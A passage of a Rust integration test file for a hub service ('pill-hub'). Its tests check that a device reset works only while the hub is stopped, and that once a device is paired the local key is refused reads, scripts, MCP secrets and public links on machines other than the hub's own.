    for paid in ["approved", "completed", "succeeded", " Approved "] {
        refuses(ended(&link, paid));
    }
    refuses(not_cancelled(&by_hand));
    seat.done("hub.ask_spend_status", not_cancelled(&link));
    let told = ask(&mut client, "Pay with Link?");
    assert_eq!((told["state"].as_str(), told["parts"][0]["answer"]["value"]["kind"].as_str(), told["parts"][0]["spec"]["next_action"]["kind"].as_str()), (Some("answered"), Some("no"), Some("not_cancelled")), "{told}");

    // Any other command is refused, in words that name what is taken.
    let refused = seat.cmd("project.create", json!({ "name": "Not the hub's" })).expect_err("refused");
    let said = refused["error"].as_str().unwrap_or_default();
    assert!(said.contains("hub.ask_spend_status") && said.contains("never `project.create`"), "{refused}");
}

/// `pill-hub reset-devices` does nothing while the hub runs, whatever became
/// of its socket's file, nor while a watchdog is there to start it; with the
/// hub stopped it signs every device out, and the first is paired anew.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn lost_devices_are_reset_only_with_the_hub_stopped() {
    let scratch = Scratch::new("reset-devices");
    let mut hub = HubProcess::start(&scratch.dir, HUB);
    let data = hub.data.display().to_string();
    let reset = |args: &[&str]| HubProcess::run_program(&[&["reset-devices", "--data", data.as_str()], args].concat());
    let paired = hub.cli(&["device", "A lost phone"]);
    let token = paired["token"].as_str().unwrap().to_owned();

    let (done, out, err) = reset(&["--yes"]);
    assert!(!done && out.is_empty() && err.contains("the hub is running"), "{out}{err}");
    // Its socket's file gone, nothing answers there; the record is still
    // open in it.
    let aside = hub.data.join("hub.sock.aside");
    std::fs::rename(hub.socket(), &aside).unwrap();
    let (done, out, err) = reset(&["--yes"]);
    assert!(!done && out.is_empty() && err.contains("the hub is running"), "{out}{err}");
    std::fs::rename(&aside, hub.socket()).unwrap();
    assert_eq!(devices(&mut hub.client()).len(), 1);
    Screen::signed_in(&mut hub.client(), &token).await;

    // Crashed, with its watchdog about to start it again.
    hub.kill();
    let watchdog = std::fs::OpenOptions::new().create(true).truncate(false).write(true).open(hub.data.join("watchdog.lock")).unwrap();
    watchdog.try_lock().unwrap();
    let (done, _, err) = reset(&["--yes"]);
    assert!(!done && err.contains("the hub is running"), "{err}");
    drop(watchdog);

    // Stopped: asked for, then done.
    let (done, _, err) = reset(&[]);
    assert!(!done && err.contains("pass --yes"), "no terminal to ask at: {err}");
    let (done, out, err) = reset(&["--yes"]);
    assert!(done, "{err}");
    let said: Value = serde_json::from_str(&out).unwrap();
    assert_eq!((said["ok"].as_bool(), &said["signed_out"]), (Some(true), &json!(["A lost phone"])), "{said}");
    let (done, out, _) = reset(&["--yes"]);
    assert!(done && serde_json::from_str::<Value>(&out).unwrap()["signed_out"] == json!([]), "again: none left");

    // The lost one's token lets nobody in; the first is paired anew.
    hub.start_again();
    let mut client = hub.client();
    assert!(devices(&mut client).is_empty());
    let mut lost = Screen::dial(&mut client).await;
    lost.say(json!({ "t": "hello", "token": token })).await;
    let why = lost.until("refusal", |f| match f {
        FeedFrame::Bye(bye) => Some(bye.reason),
        FeedFrame::Welcome(_) => panic!("a lost device was let in"),
        _ => None,
    })
    .await;
    assert!(why.contains("no paired device"), "{why}");
    let link = client.done("device.pair_link", json!({}))["output"].clone();
    let (mut screen, waiting) = Screen::waiting(&mut client, &link, "A new phone").await;
    client.done("device.approve_pairing", json!({ "request": waiting.request }));
    let token = screen.let_in().await;
    Screen::signed_in(&mut client, &token).await;
}

#[test]
fn a_folder_with_no_workspace_has_no_devices_to_reset() {
    let scratch = Scratch::new("reset-nothing");
    let data = scratch.dir.join("hub");
    let (done, _, err) = HubProcess::run_program(&["reset-devices", "--yes", "--data", &data.display().to_string()]);
    assert!(!done && err.contains("no workspace has been made here yet"), "{err}");
    assert!(!data.exists(), "nothing is made there");
}

/// A machine on the hub that answers what it is asked of its files, and
/// keeps what it was asked.
struct Machine {
    asked: Arc<Mutex<Vec<String>>>,
    task: tokio::task::JoinHandle<()>,
}

impl Drop for Machine {
    fn drop(&mut self) {
        self.task.abort();
    }
}

impl Machine {
    async fn start(hub: &Hub, node: &str, key: &str) -> Machine {
        use pill_proto::wire::*;
        let features = [WIRE_FEATURES, &[FILES_REVEAL_FEATURE, MACHINE_TELEMETRY_FEATURE]].concat();
        let Greeted::Welcomed(mut line, _) = StandIn::hello_full(&format!("ws://{}", hub.node_address()), node, key, None, false, &features).await else { panic!("not welcomed") };
        let asked = Arc::new(Mutex::new(Vec::new()));
        let kept = asked.clone();
        let task = tokio::spawn(async move {
            loop {
                let frame = match line.next(Duration::from_secs(60)).await {
                    Ok(frame) => frame,
                    Err(why) if why.contains("closed") => return,
                    Err(_) => continue,
                };
                let note = |what: &str| kept.lock().unwrap().push(what.to_owned());
                let answer = match frame {
                    HubFrame::ListFolder(order) => {
                        note("list");
                        NodeFrame::FolderPage(FolderPage { id: order.id, path: order.path, entries: Vec::new(), after: None, error: None, node: None, failure: Default::default(), truncated: None, folders_only: None, withheld: false })
                    }
                    HubFrame::ReadFile(order) => {
                        note("read");
                        NodeFrame::FilePiece(FilePiece { id: order.id, path: order.path, size: 5, text: Some("Wide.".into()), length: 5, ..FilePiece::default() })
                    }
                    HubFrame::SearchFiles(order) => {
                        note("search");
                        NodeFrame::SearchFound(SearchFound { id: order.id, matches: Vec::new(), end: Some(SearchEnd::default()) })
                    }
                    HubFrame::ListVolumes(order) => {
                        note("volumes");
                        NodeFrame::VolumesPage(VolumesPage { id: order.id, ..VolumesPage::default() })
                    }
                    HubFrame::FindFiles(order) => {
                        note("find");
                        NodeFrame::FilesFound(FilesFound { id: order.id, ..FilesFound::default() })
                    }
                    HubFrame::RecentFiles(order) => {
                        note("recent");
                        NodeFrame::RecentFilesPage(RecentFilesPage { id: order.id, ..RecentFilesPage::default() })
                    }
                    HubFrame::RevealFile(order) => {
                        note("reveal");
                        NodeFrame::FileRevealed(FileRevealed { id: order.id, path: Some(order.path), error: None })
                    }
                    HubFrame::DetectLocalSkills(order) => {
                        note("skills");
                        NodeFrame::LocalSkillsDetected(pill_proto::LocalSkillsDetected { id: order.id, ..Default::default() })
                    }
                    HubFrame::ReadMachineTelemetry(order) => {
                        note("telemetry");
                        NodeFrame::MachineTelemetry(pill_proto::wire::MachineTelemetryFrame { id: order.id, telemetry: Some(Default::default()), error: None })
                    }
                    // Asked by the hub of its own accord too, as a machine
                    // connects: not kept.
                    HubFrame::LookAround(order) => NodeFrame::Found(FoundFrame { id: order.id, ..FoundFrame::default() }),
                    HubFrame::McpTest(order) => {
                        note("mcp");
                        NodeFrame::McpTestResult(pill_proto::McpTestResult { id: order.id, server: order.server, status: pill_proto::McpServerStatus::Ok, tool_count: Some(1), error: None })
                    }
                    HubFrame::ReadChanges(order) => {
                        note("changes");
                        NodeFrame::Changes(ChangesFrame { id: order.id, thread: order.thread, branch: None, files: Vec::new(), additions: 0, deletions: 0, truncated: false, not_git: None, error: None })
                    }
                    HubFrame::ReadRewind(order) => {
                        note("rewind");
                        NodeFrame::Rewind(RewindFrame::to(order.id, order.thread))
                    }
                    // Run, or only checked it can be: its machine reached.
                    HubFrame::PageActionRun(order) => {
                        note(if order.preflight { "action checked" } else { "action" });
                        let checks = vec![PageActionCheck { check: "interpreter".into(), ok: true, detail: "sh".into() }];
                        NodeFrame::PageActionResult(PageActionResult { id: order.id, ok: true, exit_code: Some(0), timed_out: false, stdout: "{}".into(), stdout_over: false, stderr_tail: String::new(), error: None, ms: 1, checks, auth_updates: Vec::new() })
                    }
                    HubFrame::Rewind(order) => {
                        note("rewound");
                        NodeFrame::Rewind(RewindFrame::to(order.id, order.thread))
                    }
                    // Whatever step it is, it is only noted: refused in words.
                    HubFrame::Integration(order) => {
                        note("integration");
                        NodeFrame::IntegrationAnswer(pill_proto::integrations_exec::IntegrationAnswer { id: order.id, result: pill_proto::integrations_exec::IntegrationResult::Refused { reason: "not on this machine".into() } })
                    }
                    // Noted, and never answered.
                    HubFrame::HarnessSignIn(_) | HubFrame::HarnessUpdates(_) => {
                        note("harness");
                        continue;
                    }
                    HubFrame::CheckConnection(order) => {
                        note("connection");
                        NodeFrame::ConnectionChecked(ConnectionCheckFrame { id: order.id, outcome: ConnectionCheckOutcome::Ok, reason: None })
                    }
                    _ => continue,
                };
                line.send(&answer).await;
            }
        });
        Machine { asked, task }
    }

    /// What it was asked since last looked at.
    fn asked(&self) -> Vec<String> {
        std::mem::take(&mut *self.asked.lock().unwrap())
    }

    /// Waits until it was asked `what`, and forgets all it was asked.
    async fn was_asked(&self, what: &str, when: &str) {
        let until = std::time::Instant::now() + QUICK;
        while !self.asked.lock().unwrap().iter().any(|asked| asked == what) {
            assert!(std::time::Instant::now() < until, "{when}: never asked `{what}`: {:?}", self.asked.lock().unwrap());
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        self.asked();
    }
}

/// `client`'s read, off the runtime: it waits on a machine.
async fn read_as(client: &mut Client, name: &str, args: Value) -> Result<Value, String> {
    let answer = tokio::task::block_in_place(|| client.ask(json!({ "do": "read", "name": name, "args": args })));
    if answer["ok"] == true { Ok(answer["result"].clone()) } else { Err(answer["error"].as_str().unwrap_or_default().to_owned()) }
}

/// A hub in this process, by its local key, with two machines connected:
/// `This box`, which is to be its own, and `Studio`. No device is paired, and
/// no machine is the hub's own yet.
async fn two_machines(data: &std::path::Path) -> (Hub, Client, [String; 2], [Machine; 2]) {
    two_machines_told(data, |_| {}).await
}

/// [`two_machines`], the hub told what `told` says over a test's.
async fn two_machines_told(data: &std::path::Path, told: impl FnOnce(&mut Config)) -> (Hub, Client, [String; 2], [Machine; 2]) {
    std::fs::create_dir_all(data).unwrap();
    let clock = Arc::new(ManualClock::at(now_ms()));
    let mut config = Config::at(data);
    config.tick_ms = 50;
    config.clients = Some("127.0.0.1:0".into());
    told(&mut config);
    let owner = pill_hub::record::init(&config.record_path(), "A workspace", "Its owner", clock.as_ref()).unwrap().to_string();
    let hub = Hub::start(config, clock).await.unwrap();
    let mut client = Client::connect(&hub.config.socket, json!({ "kind": "member", "member": owner, "key": hub.keys.local_key() }));
    let pair = |client: &mut Client, name: &str, key: &str| client.created("node.pair", json!({ "name": name, "public_key": pill_hub::keys::digest(key) }));
    let nodes = [pair(&mut client, "This box", "own-key"), pair(&mut client, "Studio", "studio-key")];
    let machines = [Machine::start(&hub, &nodes[0], "own-key").await, Machine::start(&hub, &nodes[1], "studio-key").await];
    for node in &nodes {
        said_connected(&hub, &node.parse().unwrap()).await;
    }
    (hub, client, nodes, machines)
}

/// Says `node` is the hub's own.
async fn is_the_hubs(hub: &Hub, node: &str) {
    hub.record.hub("local-node", pill_proto::Command::HubLocalNode(pill_proto::command::HubLocalNode { node: node.parse().unwrap() })).await.unwrap();
}

/// `client`'s command, off the runtime: it may wait on a machine.
async fn cmd_as(client: &mut Client, name: &str, args: Value) -> Result<Value, String> {
    tokio::task::block_in_place(|| client.cmd(name, args)).map_err(|refused| refused["error"].as_str().unwrap_or_default().to_owned())
}

/// Once a device is paired the local key reads files on the hub's own
/// machine alone, however another is named or meant and whichever read asks,
/// and that other is never asked a thing; a paired device reads on any, and
/// so does the local key while none is paired.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_local_key_reads_on_the_hubs_own_machine_alone() {
    let scratch = Scratch::new("local-key-reads");
    let data = scratch.dir.join("hub");
    let (hub, mut client, [own, studio], machines) = two_machines(&data).await;
    let [here, there] = &machines;
    let place_on = |client: &mut Client, node: &str| {
        let places = client.get("rows", json!({ "kind": "place" }));
        places.as_array().unwrap().iter().map(|row| &row["row"]).find(|row| row["node"] == node).expect("its place")["id"].as_str().unwrap().to_owned()
    };
    let (own_place, studio_place) = (place_on(&mut client, &own), place_on(&mut client, &studio));
    let project = client.created("project.create", json!({ "name": "Film" }));
    let at_studio = client.created("thread.create", json!({ "title": "Cut the trailer", "project": project, "place": studio_place }));
    // It ran there, on a message of the owner's.
    let (ran, on_studio): (pill_proto::ThreadId, pill_proto::NodeId) = (at_studio.parse().unwrap(), studio.parse().unwrap());
    hub.transcripts.set(&ran, pill_hub::transcripts::Meta::Node(on_studio.clone()));
    let from = pill_proto::transcript::MessageFrom::Member { member: client.get("rows", json!({ "kind": "member" }))[0]["row"]["id"].as_str().unwrap().parse().unwrap() };
    let message = pill_proto::transcript::EntryBody::Message { from, text: "Cut it".into(), mentions: Vec::new(), files: Vec::new(), via: None, in_app: false, via_from: None, sender_name: None, attached: None };
    hub.transcripts.write(&on_studio, pill_proto::wire::EntryFrame { entry: Some(message), ..text_piece(&ran, 1, 1, false, "") }).await;
    // Written behind: a read of it before then finds no message.
    hub.transcripts.flush().await;
    let sheet = client.done("deliverable.register", json!({ "project": project, "name": "Sheet", "media_type": "text/plain", "source": { "kind": "node", "node": studio, "path": "/srv/sheet.txt" } }))["output"].to_string();
    let sheet = sheet.split('"').find(|word| word.starts_with("del_")).expect("the deliverable").to_owned();
    let page = client.done("sidebar_page.upsert", json!({ "slug": "files", "title": "Files", "html": "<!doctype html><title>Files</title><p>Here</p><script>pill.ready()</script>", "project": project }))["output"].to_string();
    let page = page.split('"').find(|word| word.starts_with("spg_")).expect("the page").to_owned();
    // A View reads only what it was let: this file, there. So what refuses
    // its read below is the key it is asked by.
    client.done("sidebar_page.allow_paths", json!({ "page": page, "node": studio, "paths": ["/srv/a.txt"] }));

    let on = |node: &str| {
        vec![
            ("files.list_on_node", json!({ "node": node, "path": "/srv" })),
            ("files.read_from_node", json!({ "node": node, "path": "/srv/a.txt" })),
            ("files.grep", json!({ "node": node, "path": "/srv", "query": "x" })),
            ("files.volumes", json!({ "node": node })),
            ("files.find", json!({ "node": node, "query": "a" })),
            ("files.recent", json!({ "node": node })),
            ("files.reveal", json!({ "node": node, "path": "/srv/a.txt" })),
        ]
    };
    let by_id = |node: &str, place: &str| {
        vec![
            ("files.list_on_node", json!({ "place": place, "path": "/srv" })),
            ("files.read_from_node", json!({ "place": place, "path": "/srv/a.txt" })),
            ("files.grep", json!({ "place": place, "path": "/srv", "query": "x" })),
            ("files.volumes", json!({ "place": place })),
            ("files.find", json!({ "place": place, "query": "a" })),
            ("files.recent", json!({ "place": place })),
            ("files.reveal", json!({ "place": place, "path": "/srv/a.txt" })),
            ("files.stream_ticket", json!({ "target": { "kind": "node", "node": node, "path": "/srv/a.txt" } })),
            ("files.stream_ticket", json!({ "target": { "kind": "node", "place": place, "path": "/srv/a.txt" } })),
            ("node.detect_local_skills", json!({ "node": node })),
            ("node.telemetry", json!({ "node": node })),
        ]
    };
    let mut elsewhere = [on("Studio"), on(&studio), by_id(&studio, &studio_place)].concat();
    elsewhere.extend([
        ("files.reveal", json!({ "thread": at_studio, "path": "a.txt" })),
        ("files.stream_ticket", json!({ "target": { "kind": "node", "thread": at_studio, "path": "a.txt" } })),
        ("files.stream_ticket", json!({ "target": { "kind": "deliverable_revision", "deliverable": sheet } })),
        ("thread.changes", json!({ "thread": at_studio })),
        ("thread.rewind_preview", json!({ "thread": at_studio, "message_seq": 1 })),
        // A View's bridge calls Pill again.
        ("sidebar_page.call", json!({ "page": page, "tool": "files_read_from_node", "args": { "node": "Studio", "path": "/srv/a.txt" } })),
    ]);
    let mine = [on("This box"), on(&own), by_id(&own, &own_place)].concat();

    // None paired: all of it.
    client.get("found", json!({ "node": studio, "fresh": true }));
    for (name, args) in elsewhere.iter().chain(&mine) {
        read_as(&mut client, name, args.clone()).await.unwrap_or_else(|why| panic!("before any device, `{name}` {args}: {why}"));
    }
    assert!(!there.asked().is_empty() && !here.asked().is_empty());

    let token = "a-token-of-his-phone";
    client.done("device.pair", a_device(token));
    let mut phone = Screen::signed_in(&mut client, token).await;

    // A hub that runs no node of its own has no machine for it at all.
    for (name, args) in elsewhere.iter().chain(&mine) {
        let why = read_as(&mut client, name, args.clone()).await.expect_err(name);
        assert!(why.contains(PAIRED), "`{name}` {args}: {why}");
    }
    for name in ["git.detect", "memory.detect"] {
        assert!(read_as(&mut client, name, json!({ "fresh": true })).await.unwrap_err().contains(PAIRED), "{name}");
    }
    is_the_hubs(&hub, &own).await;

    for (name, args) in &elsewhere {
        let why = read_as(&mut client, name, args.clone()).await.expect_err(name);
        assert!(why.contains(PAIRED) && why.contains(&format!("reset-devices --data \"{}\"", data.display())), "`{name}` {args}: {why}");
    }
    for (what, more) in [("found", json!({ "node": studio, "fresh": true, "folders": ["/srv"] })), ("session", json!({ "node": studio, "source": "~/.codex/sessions", "session": "s1" }))] {
        let refused = client.try_get(what, more).expect_err(what);
        assert!(refused.to_string().contains(PAIRED), "`{what}`: {refused}");
    }
    let cli = json!({ "forge": "github", "login": "ana", "sign_in": { "kind": "cli", "node": studio } });
    assert!(read_as(&mut client, "git.verify", cli.clone()).await.unwrap_err().contains(PAIRED));
    // A link anyone may download by, to a file there: refused for the machine
    // it is on, before the relay it needs is looked for (there is none here).
    let link = |on: Value| {
        let mut args = json!({ "path": "/srv/a.txt" });
        args.as_object_mut().unwrap().extend(on.as_object().unwrap().clone());
        args
    };
    let links = [link(json!({ "node": studio })), link(json!({ "node": "Studio" })), link(json!({ "place": studio_place }))];
    for args in &links {
        let why = read_as(&mut client, "files.download_link", args.clone()).await.unwrap_err();
        assert!(why.contains(PAIRED) && why.contains("reset-devices --data"), "{args}: {why}");
    }
    assert_eq!(there.asked(), Vec::<String>::new(), "it is never asked");
    for args in [link(json!({ "node": own })), link(json!({ "node": "This box" })), link(json!({}))] {
        let why = read_as(&mut client, "files.download_link", args.clone()).await.unwrap_err();
        assert!(!why.contains(PAIRED) && why.contains("goes through pill.link"), "{args}: {why}");
    }
    for args in links {
        let why = phone.read("files.download_link", args.clone()).await.unwrap_err();
        assert!(!why.contains(PAIRED) && why.contains("goes through pill.link"), "from a paired device, {args}: {why}");
    }

    // Its own machine, and what the hub keeps itself: as ever. Named as the
    // hub's, its place is `This machine`, one of another id.
    here.asked();
    let own_place = place_on(&mut client, &own);
    let mine = [on("This box"), on(&own), by_id(&own, &own_place)].concat();
    for (name, args) in &mine {
        read_as(&mut client, name, args.clone()).await.unwrap_or_else(|why| panic!("on its own machine, `{name}` {args}: {why}"));
    }
    // Named by nothing, it is the hub's own that is meant.
    read_as(&mut client, "files.read_from_node", json!({ "path": "/srv/a.txt" })).await.unwrap();
    assert!(!here.asked().is_empty());
    client.get("found", json!({ "node": own, "fresh": true }));
    read_as(&mut client, "files.upload_ticket", json!({ "upload_id": "upl-1" })).await.unwrap();
    for name in ["git.detect", "memory.detect"] {
        let found = read_as(&mut client, name, json!({ "fresh": true })).await.unwrap();
        let on: Vec<&str> = found["machines"].as_array().unwrap().iter().map(|m| m["node"].as_str().unwrap()).collect();
        assert_eq!(on, [own.as_str()], "{name}");
    }
    assert_eq!(there.asked(), Vec::<String>::new());

    // The phone reads on any.
    for (name, args) in elsewhere.iter().chain(&mine) {
        phone.read(name, args.clone()).await.unwrap_or_else(|why| panic!("from a paired device, `{name}` {args}: {why}"));
    }
    let said = phone.read("git.verify", cli).await.unwrap();
    assert!(!said.to_string().contains(PAIRED), "{said}");
    assert!(!there.asked().is_empty());

    // Its own machine gone, nothing stands in for it.
    drop(phone);
    let [here, there] = machines;
    drop(here);
    said_gone(&hub, &own.parse().unwrap()).await;
    let why = read_as(&mut client, "files.read_from_node", json!({ "path": "/srv/a.txt" })).await.unwrap_err();
    assert!(why.contains(PAIRED), "the one machine connected is another: {why}");
    assert_eq!(there.asked(), Vec::<String>::new());
}

/// What a View sends for a member who showed the local key alone goes on as
/// that key's, as the same words sent without the View do.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_view_is_no_way_round_the_local_keys_mark() {
    let scratch = Scratch::new("local-key-view");
    let hub = HubProcess::start(&scratch.dir, HUB);
    let mut client = hub.client();
    client.harness("a-harness");
    let project = client.created("project.create", json!({ "name": "A project" }));
    let thread = client.created("thread.create", json!({ "title": "Working", "harness": "a-harness", "project": project }));
    let page = client.done("sidebar_page.upsert", json!({ "slug": "work", "title": "Work", "html": "<!doctype html><title>Work</title><p>Here</p><script>pill.ready()</script>", "project": project }))["output"].to_string();
    let page = page.split('"').find(|word| word.starts_with("spg_")).expect("the page").to_owned();
    let paired = hub.cli(&["device", "A phone"]);
    let mut phone = Screen::signed_in(&mut client, paired["token"].as_str().unwrap()).await;
    let says = |text: &str| json!({ "page": page, "tool": "thread_send", "args": { "thread": thread, "text": text } });
    phone.read("sidebar_page.call", says("From the phone")).await.unwrap();
    read_as(&mut client, "sidebar_page.call", says("From the key")).await.unwrap();
    let row = client.get("row", json!({ "kind": "thread", "id": thread }));
    let told: Vec<(&str, bool)> = row["row"]["queued"].as_array().unwrap().iter().map(|m| (m["text"].as_str().unwrap(), m["local_key"] == true)).collect();
    let marked = |words: &str| told.iter().filter(|(text, _)| text.contains(words)).map(|(_, marked)| *marked).collect::<Vec<_>>();
    assert_eq!((marked("From the phone"), marked("From the key")), (vec![false], vec![true]), "{told:?}");
}

/// Refused, a pasted MCP server's secret is never kept, nor one kept written
/// over; nor is a server elsewhere tried. Nor does the local key make a
/// card's link public, or say yes to one.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_refused_mcp_server_keeps_no_secret_and_no_card_goes_public() {
    let scratch = Scratch::new("local-key-mcp");
    let hub = HubProcess::start(&scratch.dir, HUB);
    let mut client = hub.client();
    let node = hub.pair("Studio").0;
    let server = |name: &str, secret: &str| json!({ "name": name, "host_node": node, "transport": { "kind": "http", "url": "https://mcp.example.com/mcp" }, "secrets": [{ "name": "Authorization", "value": secret }] });
    // None paired: kept, as at a first launch.
    let first = client.created("mcp_server.add", server("first", "synthetic-first"));
    let secrets = |client: &mut Client| client.get("secrets", json!({}));
    let kept = secrets(&mut client);
    assert!(kept.to_string().contains(&format!("mcp/{first}/")), "the premise: {kept}");
    let rows = |client: &mut Client| client.get("rows", json!({ "kind": "mcp_server" }));
    let was = rows(&mut client);

    let paired = hub.cli(&["device", "A phone"]);
    let mut phone = Screen::signed_in(&mut client, paired["token"].as_str().unwrap()).await;
    let held = [
        ("mcp_server.add", server("second", "synthetic-second")),
        ("mcp_server.update", json!({ "id": first, "secrets": [{ "name": "Authorization", "value": "synthetic-other" }] })),
        ("mcp_server.update", json!({ "id": first, "secrets": [{ "name": "Authorization" }, { "name": "X-Key", "value": "synthetic-new" }] })),
        ("mcp_server.set_access", json!({ "id": first, "access": { "audience": { "kind": "all" }, "runtime": { "kind": "all" } } })),
        ("mcp_server.test", json!({ "id": first })),
        ("node.join_token", json!({})),
        ("workspace.move_hub", json!({ "to": "https://hub.example.com" })),
        ("workspace.set_folder_access", json!({ "mode": "fine_grained" })),
        ("card.set_public_links", json!({ "allow": true })),
        ("snippet.save", json!({ "title": "Go", "body": "Go on" })),
        ("composer_draft.put", json!({ "target": "new:home", "words": "Go on", "client_updated_at": 1 })),
    ];
    for (name, args) in &held {
        let refused = client.cmd(name, args.clone()).expect_err(&format!("`{name}` {args} by the local key"));
        let said = refused["error"].as_str().unwrap_or_default();
        assert!(said.contains(PAIRED) && said.contains("reset-devices --data"), "`{name}`: {refused}");
    }
    // The names kept, and how often each was written: nothing moved.
    assert_eq!(secrets(&mut client), kept);
    assert_eq!(rows(&mut client), was);
    for (name, args) in [("cards.share", json!({ "card": "crd_01JD0000000000000000000001" })), ("cards.approve", json!({ "ask": "ask_01JD0000000000000000000001", "choice": "always", "password": "open sesame" }))] {
        assert!(read_as(&mut client, name, args.clone()).await.unwrap_err().contains(PAIRED), "{name}");
        assert!(!phone.read(name, args).await.unwrap_err().contains(PAIRED), "{name}: only not there");
    }

    for (name, args) in &held {
        phone.done(name, args.clone()).await;
    }
    let now = secrets(&mut client);
    assert_ne!(now, kept, "kept from a paired device");
}

/// Nothing of the local key's runs on another machine once a device is
/// paired: no View's script said yes to, run or checked, and no connection's
/// check; and it publishes no View at all, with an action or none, on the
/// hub's own machine either. No machine is asked a thing by what is refused.
/// What was published already runs on the hub's own, and a paired device does
/// all of it on any.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_local_key_runs_nothing_on_another_machine() {
    let scratch = Scratch::new("local-key-runs");
    let (hub, mut client, [own, studio], [here, there]) = two_machines(&scratch.dir.join("hub")).await;
    is_the_hubs(&hub, &own).await;
    let project = client.created("project.create", json!({ "name": "Film" }));
    let view = |slug: &str, script: &str, targets: &[Option<&str>]| {
        let actions: Vec<Value> = targets
            .iter()
            .enumerate()
            .map(|(at, node)| match node {
                Some(node) => json!({ "name": format!("a{at}"), "script": script, "target_node": node }),
                None => json!({ "name": format!("a{at}"), "script": script }),
            })
            .collect();
        json!({ "slug": slug, "title": "Releases", "html": "<!doctype html><title>Releases</title><p>Here</p><script>pill.ready()</script>", "status": "pinned", "project": project, "actions": actions })
    };
    let connection = |name: &str, runs_on: Value| json!({ "name": name, "runs_on": runs_on, "backend": { "type": "cli", "program": "notes", "health_cmd": ["notes", "status"] } });
    let on = |node: &str| json!({ "on": "node", "node": node });
    let id = |answer: &Value, prefix: &str| answer.to_string().split('"').find(|word| word.starts_with(prefix)).expect("its id").to_owned();

    // None paired: all of it, there too.
    let page = cmd_as(&mut client, "sidebar_page.upsert", view("there", "echo '{}'", &[Some(&studio)])).await.unwrap();
    let page = id(&page["output"], "spg_");
    there.was_asked("action checked", "published before any device").await;
    read_as(&mut client, "sidebar_page.action_run", json!({ "page": page, "action": "a0" })).await.unwrap();
    there.was_asked("action", "run before any device").await;
    read_as(&mut client, "sidebar_page.action_preflight", json!({ "page": page })).await.unwrap();
    there.was_asked("action checked", "checked before any device").await;
    let reads = cmd_as(&mut client, "connection.make", connection("There", on(&studio))).await.unwrap();
    let reads = id(&reads["output"], "con_");
    there.was_asked("connection", "made before any device").await;
    let mine = cmd_as(&mut client, "sidebar_page.upsert", view("here", "echo '{}'", &[Some(&own)])).await.unwrap();
    let mine = id(&mine["output"], "spg_");
    here.was_asked("action checked", "published on its own").await;
    let near = cmd_as(&mut client, "connection.make", connection("Here", on(&own))).await.unwrap();
    let near = id(&near["output"], "con_");
    here.was_asked("connection", "made on its own").await;

    let token = "a-token-of-his-phone";
    client.done("device.pair", a_device(token));
    let mut phone = Screen::signed_in(&mut client, token).await;
    hub.settle().await;
    here.asked();
    there.asked();

    let other = json!({ "type": "cli", "program": "other", "health_cmd": ["other", "status"] });
    let held = [
        ("sidebar_page.upsert", view("new", "echo '{\"new\":1}'", &[Some(&studio)])),
        ("sidebar_page.upsert", view("mixed", "echo '{\"new\":2}'", &[Some(&own), Some(&studio)])),
        ("sidebar_page.upsert", view("there", "echo '{\"new\":3}'", &[Some(&studio)])),
        ("sidebar_page.upsert", view("unsaid", "echo '{\"new\":4}'", &[None])),
        ("sidebar_page.upsert", view("own", "echo '{\"new\":5}'", &[Some(&own)])),
        // Its page alone, which runs in the owner's app as him.
        ("sidebar_page.upsert", view("plain", "", &[])),
        ("sidebar_page.upsert", json!({ "page": mine, "html": "<!doctype html><title>Other</title><p>Other</p><script>pill.ready()</script>" })),
        ("sidebar_page.upsert", json!({ "page": mine, "title": "Other" })),
        ("sidebar_page.action_approve", json!({ "page": page, "action": "a0" })),
        ("connection.make", connection("Another", on(&studio))),
        ("connection.make", connection("Any", json!({ "on": "kind", "kind": "any" }))),
        ("connection.update", json!({ "connection": reads, "backend": other })),
        ("connection.update", json!({ "connection": near, "backend": other, "runs_on": on(&studio) })),
        ("connection.test", json!({ "connection": reads })),
    ];
    let pages = |client: &mut Client| client.get("rows", json!({ "kind": "sidebar_page" }));
    let was = pages(&mut client);
    // One named by a file is refused for the key, before the file is looked
    // for (there is none).
    let by_path = json!({ "slug": "file", "title": "File", "project": project, "path": "/srv/no-such-view.html" });
    let why = cmd_as(&mut client, "sidebar_page.upsert", by_path).await.unwrap_err();
    assert!(why.contains(PAIRED), "{why}");
    for (name, args) in &held {
        let why = cmd_as(&mut client, name, args.clone()).await.expect_err(&format!("`{name}` {args} by the local key"));
        assert!(why.contains(PAIRED) && why.contains("reset-devices --data"), "`{name}` {args}: {why}");
    }
    let ran = [
        ("sidebar_page.action_run", json!({ "page": page, "action": "a0" })),
        ("sidebar_page.action_preflight", json!({ "page": page, "action": "a0" })),
        ("sidebar_page.action_preflight", json!({ "page": page })),
    ];
    for (name, args) in &ran {
        let why = read_as(&mut client, name, args.clone()).await.expect_err(name);
        assert!(why.contains(PAIRED), "`{name}` {args}: {why}");
    }
    hub.settle().await;
    assert_eq!((here.asked(), there.asked()), (Vec::<String>::new(), Vec::new()), "neither is ever asked");
    assert_eq!(pages(&mut client), was, "no View was made or changed");

    // What is on the hub's own machine already, as ever.
    read_as(&mut client, "sidebar_page.action_run", json!({ "page": mine, "action": "a0" })).await.unwrap();
    here.was_asked("action", "run on its own").await;
    read_as(&mut client, "sidebar_page.action_preflight", json!({ "page": mine })).await.unwrap();
    here.was_asked("action checked", "checked on its own").await;
    cmd_as(&mut client, "connection.test", json!({ "connection": near })).await.unwrap();
    here.was_asked("connection", "checked on its own").await;
    hub.settle().await;
    assert_eq!(there.asked(), Vec::<String>::new(), "nor is it by any of that");

    // The phone does all of it, there: a yes to the action as it shows it by
    // then, published again above.
    for (name, args) in &held {
        let mut args = args.clone();
        if *name == "sidebar_page.action_approve" {
            let views = pages(&mut client);
            let shown = views.as_array().unwrap().iter().map(|row| &row["row"]).find(|row| row["id"] == page.as_str()).expect("the View");
            args["expected_closure_sha256"] = shown["actions"][0]["closure_sha256"].clone();
        }
        phone.done(name, args).await;
    }
    for (name, args) in &ran {
        phone.read(name, args.clone()).await.unwrap_or_else(|why| panic!("from a paired device, `{name}` {args}: {why}"));
    }
    there.was_asked("action", "from a paired device").await;
}

/// A program named to be added as a plugin, or as a sandbox provider, is not
/// run for the local key once a device is paired, not even to be checked,
/// and no secret pasted with it is kept.
